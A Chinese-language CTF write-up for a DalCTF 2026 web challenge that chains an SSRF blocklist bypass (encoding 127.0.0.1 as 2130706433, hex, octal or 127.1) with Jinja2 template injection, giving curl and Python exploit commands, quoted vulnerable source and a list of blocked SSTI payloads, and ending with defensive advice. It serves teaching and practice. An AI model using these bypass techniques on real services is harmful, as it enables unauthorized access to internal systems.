# 67 — Writeup

## 题目信息
- **比赛：** DalCTF 2026
- **类别：** web
- **分值：** 500
- **作者：** C00kieSn4tcher
- **Flag 格式：** `dalctf2026{***REDACTED***}`

## 题目描述
> got a joke? drop the URL and we will validate it.
> if it ain't 67 we don't wanna hear it twin.

靶机开放 HTTP 80 端口。页面标题为 "67 Joke Validator"，提供一个表单让用户提交 URL，服务端会抓取该 URL 并返回内容。

## 漏洞链概述
**SSRF (IP 编码绕过) → SSTI (Jinja2) → flag**

整个攻击链分为两步：
1. 利用 SSRF 绕过 IP 黑名单，让服务端向自身 `127.0.0.1` 发起请求
2. 利用 SSTI 让 Jinja2 模板渲染结果等于 `"67"`，触发 flag 返回逻辑

---

## 第一步：侦察 (Reconnaissance)

### 1.1 访问首页
访问 `http://target:80/`，页面是一个 "67 Joke Validator" 表单，接受一个 URL 输入框，提交到 `/fetch`。

查看页面 HTML 源码（`index.html`），在 `<head>` 末尾发现 HTML 注释：
```html
<!-- /source -->
```
这提示我们去访问 `/source` 端点。

### 1.2 获取源码提示
访问 `http://target:80/source`，返回一段 Python 源码片段：
```python
import re
from urllib.parse import urlparse

BLOCKED_HOSTS = {"127.0.0.1", "localhost", "0.0.0.0", "::1"}
BLOCKED_REGEX = re.compile(
    r"^(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|169\.254\.)"
)

def is_blocked(url: str) -> bool:
    host = urlparse(url).hostname
    if host is None:
        return True
    if host in BLOCKED_HOSTS:
        return True
    if BLOCKED_REGEX.match(host):
        return True
    return False

# try /jokes/1
```

关键信息：
- `is_blocked()` 对 URL 的 hostname 做**字符串级别**的黑名单检查
- 黑名单包含 `127.0.0.1`、`localhost`、`0.0.0.0`、`::1` 和私有 IP 段
- 注释提示去访问 `/jokes/1`

### 1.3 探索 /jokes 端点
访问 `http://target:80/jokes/1`，返回：`Why is 6 afraid of 7?`

尝试访问 `http://target:80/jokes/67`，返回 `403`：
```
LMAOOOOOOOOOOOOOOOO TRY AGAIN LIL BRO
```
说明直接访问 `67` 被拦截，需要用其他方式让结果等于 `"67"`。

其他 joke 值（用于理解题目逻辑）：
- `/jokes/0` → `twin u are not sherlock`
- `/jokes/2` → `don't bruteforce i told u it's 67`
- `/jokes/3` → `even a boomer would know what is 67`
- `/jokes/5` → `67 bro`
- `/jokes/6` → `twin IT'S 67 PLZ`

---

## 第二步：源码分析

通过分析完整源码（`app.py`），理解三个关键组件：

### 2.1 /fetch 端点 — SSRF 入口
```python
@app.route("/fetch", methods=["POST"])
def fetch():
    url = request.form.get("url", "").strip()
    parsed_url = urlparse(url)
    if parsed_url.scheme == "https" or (
        parsed_url.port is not None and parsed_url.port != 80
    ):
        return "Wrong port lil bro. only port 80 is allowed, that is HTTP", 400
    if is_blocked(url):
        return "Blocked: that host is not allowed.", 403
    try:
        resp = _session().get(url, timeout=5, allow_redirects=False)
        return resp.text[:5000], 200
    except ConnectionError:
        return "Blocked: that host is not allowed.", 403
```

- 接受 POST 表单参数 `url`
- 只允许 HTTP（非 HTTPS），只允许端口 80
- 调用 `is_blocked()` 做字符串级别的 IP 黑名单检查
- 使用 `LockedAdapter` 的 session 发起请求，**不跟随重定向**（`allow_redirects=False`）
- 返回抓取内容的前 5000 字符

### 2.2 is_blocked() vs LockedAdapter — 关键矛盾
```python
def is_blocked(url: str) -> bool:
    host = urlparse(url).hostname
    if host is None:
        return True
    if host in BLOCKED_HOSTS:       # 字符串匹配
        return True
    if BLOCKED_REGEX.match(host):  # 正则匹配
        return True
    return False

class LockedAdapter(HTTPAdapter):
    _ALLOWED = {"127.0.0.1", "::1"}  # 注意：允许 127.0.0.1!

    def send(self, request, *args, **kwargs):
        host = urlparse(request.url).hostname
        infos = socket.getaddrinfo(host, None)
        resolved = {info[4][0] for info in infos}
        if not resolved.issubset(self._ALLOWED):
            raise ConnectionError("blocked: resolves outside loopback")
        return super().send(request, *args, **kwargs)
```

**关键发现：** 存在两层检查，但它们检查的对象不同：
- `is_blocked()`：检查 URL 中的**原始字符串**（hostname 字面值）
- `LockedAdapter`：检查 DNS **解析后的实际 IP**，且**允许** `127.0.0.1` 和 `::1`

这意味着：如果能找到一个 IP 表示形式，它不在 `is_blocked()` 的字符串黑名单中，但 DNS 解析后等于 `127.0.0.1`，就能绕过 `is_blocked()` 的检查，同时通过 `LockedAdapter` 的验证。

### 2.3 /jokes/<joke_id> 端点 — SSTI 入口
```python
@app.route("/jokes/<joke_id>")
def joke(joke_id):
    if joke_id == "67":
        return "LMAOOOOOOOOOOOOOOOO TRY AGAIN LIL BRO", 403

    try:
        id_num = int(joke_id)
        return JOKES.get(id_num, "joke not found"), 200
    except ValueError:
        pass

    if request.remote_addr != "127.0.0.1":
        return "joke not found", 404

    for term in _SSTI_BLOCKED:
        if term in joke_id:
            return "nahh bruh try smth else", 403

    result = render_template_string(joke_id)
    if result.strip() == "67":
        return FLAG
    return "nope try again", 200
```

**关键逻辑：**
1. 如果 `joke_id` 直接等于 `"67"` → 403 拒绝
2. 尝试 `int(joke_id)` → 如果成功，返回 joke 字典中的值
3. 如果 `int()` 失败（`ValueError`，即非数字字符串）：
   - 检查 `request.remote_addr` 是否为 `127.0.0.1`（即请求必须来自本机/SSRF）
   - 检查 SSTI 黑名单 `_SSTI_BLOCKED`
   - 调用 `render_template_string(joke_id)` — **Jinja2 SSTI！**
   - 如果渲染结果 `.strip() == "67"` → 返回 FLAG

### 2.4 SSTI 黑名单
```python
_SSTI_BLOCKED = {
    "FLAG", "config", "__", "_", "attr", "[",
    "\\x5f", "\\u005f", "request", "session", "7*7", "passwd",
}
```

黑名单拦截了常见的 SSTI RCE 利用路径：
- `_` 和 `__` → 阻止 `__class__`、`__subclasses__`、`__mro__` 等 Python 对象遍历
- `attr` → 阻止 `|attr()` 过滤器
- `[` → 阻止数组索引 `[0]`
- `\x5f` 和 `\u005f` → 阻止用十六进制/Unicode 编码绕过下划线
- `config`、`request`、`session` → 阻止访问 Flask 内置对象
- `7*7` → 阻止经典的 SSTI 探测 payload `{{7*7}}`

**但关键点是：** 不需要 RCE！只需要让模板渲染结果等于 `"67"`。简单的算术表达式即可满足条件。

---

## 第三步：SSRF 绕过 — IP 编码

### 3.1 绕过原理
`is_blocked()` 只检查 hostname 的**字符串字面值**。`127.0.0.1` 作为字符串在黑名单中，但 `127.0.0.1` 的其他等价表示不在黑名单中。

以下 IP 表示方式都能被 `socket.getaddrinfo()` 解析为 `127.0.0.1`，且不在 `is_blocked()` 的黑名单中：

| 表示方式 | 值 | is_blocked | 解析结果 |
|---|---|---|---|
| 十进制整数 | `2130706433` | False | 127.0.0.1 |
| 短格式 | `127.1` | False | 127.0.0.1 |
| 十六进制 | `0x7f000001` | False | 127.0.0.1 |
| 八进制 | `017700000001` | False | 127.0.0.1 |

计算验证：`127×256³ + 0×256² + 0×256 + 1 = 2130706433`

### 3.2 为什么 LockedAdapter 允许
`LockedAdapter._ALLOWED = {"127.0.0.1", "::1"}`，解析后的 IP 是 `127.0.0.1`，属于允许集合的子集，因此请求被放行。

### 3.3 推荐使用十进制 `2130706433`
十进制整数格式最通用，在所有操作系统上都能正确解析。

---

## 第四步：SSTI Payload 构造

### 4.1 目标
需要一个 Jinja2 模板表达式，满足：
1. 渲染结果为 `"67"`
2. 不包含 `_SSTI_BLOCKED` 中的任何子串

### 4.2 可用 Payload 分析

| Payload | 渲染结果 | 是否触发黑名单 | 可用 |
|---|---|---|---|
| `{{67}}` | `"67"` | 无 | ✅ |
| `{{1*67}}` | `"67"` | 无（"1*67" 不含 "7*7"） | ✅ |
| `{{100-33}}` | `"67"` | 无 | ✅ |
| `{{68-1}}` | `"67"` | 无 | ✅ |
| `{{7*9+4}}` | `"67"` | 无 | ✅ |
| `{{7*7}}` | `"49"` | 触发 "7*7" | ❌ |

**注意：** `7*7` 被专门列入黑名单，它会拦截经典的 SSTI 探测 payload `{{7*7}}`。但 `{{1*67}}` 不包含 `7*7` 子串（字符串为 `1*67`，不是 `7*7`），因此可以通过。

### 4.3 推荐 Payload
- `{{67}}` — 最简洁，直接输出字面量 67
- `{{1*67}}` — 展示了模板表达式求值能力，更清晰地证明 SSTI

---

## 第五步：完整利用

### 5.1 攻击流程
```
攻击者 → POST /fetch (url=http://2130706433/jokes/{{1*67}})
  → is_blocked("2130706433") = False  (字符串不在黑名单)
  → LockedAdapter 解析 2130706433 → 127.0.0.1 (允许)
  → 服务端 GET http://127.0.0.1/jokes/{{1*67}}
    → /jokes/<joke_id> 路由，joke_id = "{{1*67}}"
    → joke_id != "67" ✓
    → int("{{1*67}}") → ValueError ✓
    → request.remote_addr == "127.0.0.1" ✓ (请求来自服务端自身)
    → _SSTI_BLOCKED 检查通过 ✓
    → render_template_string("{{1*67}}") → "67"
    → "67" == "67" ✓ → 返回 FLAG
```

### 5.2 利用命令

**方法一：curl**
```bash
# 使用 {{67}} payload
curl -s -X POST http://target:80/fetch \
  -d 'url=http://2130706433/jokes/{{67}}'

# 或使用 {{1*67}} payload
curl -s -X POST http://target:80/fetch \
  -d 'url=http://2130706433/jokes/{{1*67}}'
```

**方法二：curl（使用 127.1 短格式 IP）**
```bash
curl -s -X POST http://target:80/fetch \
  -d 'url=http://127.1/jokes/{{67}}'
```

**方法三：Python requests**
```python
import requests

url = "http://target:80/fetch"
payload_url = "http://2130706433/jokes/{{1*67}}"

r = requests.post(url, data={"url": payload_url})
print(r.text)
# 输出: dalctf2026{***REDACTED***}
```

**方法四：浏览器表单**
在首页表单的 URL 输入框中输入：
```
http://2130706433/jokes/{{67}}
```
点击 "Validate" 按钮提交。

### 5.3 获取结果
服务端返回的响应体即为 flag（格式 `dalctf2026{***REDACTED***}`）。

---

## 替代方案与扩展

### 替代 SSRF 绕过
除十进制 `2130706433` 外，以下 IP 编码均可绕过 `is_blocked()`：
- `http://127.1/jokes/{{67}}` — 短格式 IP
- `http://0x7f000001/jokes/{{67}}` — 十六进制
- `http://017700000001/jokes/{{67}}` — 八进制

### 替代 SSTI Payload
任何渲染结果为 `"67"` 且不触发黑名单的表达式均可：
- `{{67}}` — 字面量
- `{{1*67}}` — 乘法
- `{{100-33}}` — 减法
- `{{7*9+4}}` — 混合运算

### 不可用的 Payload（被黑名单拦截）
- `{{7*7}}` — 被 `7*7` 拦截（且结果为 49，非 67）
- `{{ ''.__class__ }}` — 被 `_` 和 `__` 拦截
- `{{ config }}` — 被 `config` 拦截
- `{{ request }}` — 被 `request` 拦截
- `{{ ''|attr('__class__') }}` — 被 `attr` 和 `_` 拦截

---

## 防御建议
1. **SSRF 防御：** IP 黑名单应检查解析后的 IP，而非原始字符串。应对所有 IP 编码格式（十进制、十六进制、八进制、短格式）进行归一化后再检查。
2. **SSTI 防御：** 避免将用户输入直接传入 `render_template_string()`。如需动态模板，应使用沙箱环境或预定义模板变量。
3. **纵深防御：** 不应仅依赖黑名单；应采用白名单机制（只允许访问已知安全的外部域名）。
4. **IP 解析归一化：** 使用 `ipaddress` 模块解析 IP，检查是否为私有/环回地址，而非字符串匹配。

---

## 关键知识点总结
1. **SSRF IP 编码绕过：** `is_blocked()` 检查原始字符串，`LockedAdapter` 检查解析后的 IP。使用十进制 `2130706433`（= `127.0.0.1`）绕过字符串黑名单。
2. **SSTI 算术求值：** `render_template_string("{{1*67}}")` 求值为 `"67"`。黑名单拦截了 RCE 路径（`__`、`_`、`attr`、`[`、`config`、`request`），但未拦截简单算术。
3. **`7*7` 过滤器：** 专门拦截经典 SSTI 探测 payload `{{7*7}}`，但 `{{1*67}}` 不含 `7*7` 子串，可绕过。
4. **remote_addr 检查：** SSTI 路径要求 `request.remote_addr == "127.0.0.1"`，只有通过 SSRF 从本机访问才能触发。